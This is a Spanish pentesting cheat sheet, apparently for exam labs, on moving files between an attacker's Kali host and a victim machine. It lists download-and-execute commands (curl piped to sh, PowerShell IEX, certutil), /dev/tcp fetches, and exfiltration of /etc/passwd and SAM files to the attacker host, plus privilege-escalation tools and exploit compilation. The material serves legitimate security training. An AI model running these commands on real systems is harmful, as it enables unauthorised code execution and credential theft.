# Comandos — Transferencia de archivos

> Variables: `$LHOST` (tu Kali), `$IP` (víctima). Monta el servidor en tu Kali desde la carpeta con los archivos.

## Servidor en Kali

```bash
# HTTP (lo más usado)
python3 -m http.server 80
# SMB (útil para Windows)
impacket-smbserver share $(pwd) -smb2support
impacket-smbserver share $(pwd) -smb2support -user u -password p   # con auth
# FTP
python3 -m pyftpdlib -p 21 -w
# Netcat (receptor)
nc -lvnp 4444 > fichero
```

---

## Descargar EN LA VÍCTIMA

### Linux

```bash
wget http://$LHOST/linpeas.sh -O /tmp/linpeas.sh
curl http://$LHOST/linpeas.sh -o /tmp/linpeas.sh
curl http://$LHOST/x | sh                     # ejecutar sin tocar disco
# Sin wget/curl
exec 3<>/dev/tcp/$LHOST/80; echo -e "GET /f HTTP/1.0\r\n\r\n" >&3; cat <&3
scp user@$LHOST:/ruta/fichero .
```

### Windows

```powershell
# PowerShell
powershell -c "Invoke-WebRequest http://$LHOST/nc.exe -OutFile C:\temp\nc.exe"
powershell -c "(New-Object Net.WebClient).DownloadFile('http://$LHOST/x.exe','C:\temp\x.exe')"
IEX(New-Object Net.WebClient).DownloadString('http://$LHOST/PowerUp.ps1')   # en memoria
# certutil
certutil -urlcache -split -f http://$LHOST/x.exe C:\temp\x.exe
# SMB (desde impacket-smbserver)
copy \\$LHOST\share\x.exe C:\temp\x.exe
# curl.exe (Windows 10+)
curl http://$LHOST/x.exe -o C:\temp\x.exe
```

---

## Subir DESDE LA VÍCTIMA a Kali

```bash
# Netcat
# Kali:  nc -lvnp 4444 > salida
# Víctima: nc $LHOST 4444 < fichero
# curl POST a un server que reciba (o usa smbserver y copia al share)
curl -F 'f=@/etc/passwd' http://$LHOST/      # si tienes un uploader
# SMB (Windows → Kali)
copy C:\loot\sam.save \\$LHOST\share\
```

---

## Binarios útiles para subir

| Herramienta | Para | Ruta en Kali |
|-------------|------|--------------|
| `linpeas.sh` / `winPEASany.exe` | enum privesc | `/usr/share/peass/` |
| `nc.exe` | shells Windows | `/usr/share/windows-resources/binaries/` |
| `pspy64` | procesos/cron Linux | (github) |
| `chisel` | túneles | (github) |
| `PrintSpoofer.exe` / `GodPotato` | token privesc | (github) |

## Compilar exploits

```bash
# Windows desde Kali (mingw)
x86_64-w64-mingw32-gcc exploit.c -o exploit.exe        # 64-bit
i686-w64-mingw32-gcc exploit.c -o exploit32.exe        # 32-bit
# Linux
gcc -o exploit exploit.c                                # compila en una máquina del mismo tipo/arch
gcc -m32 -o exploit exploit.c                           # 32-bit
```

> Recuerda: en el examen, lo que bajes del entorno hay que **borrarlo** al terminar, y solo puedes bajar lo necesario para comprometer la máquina.
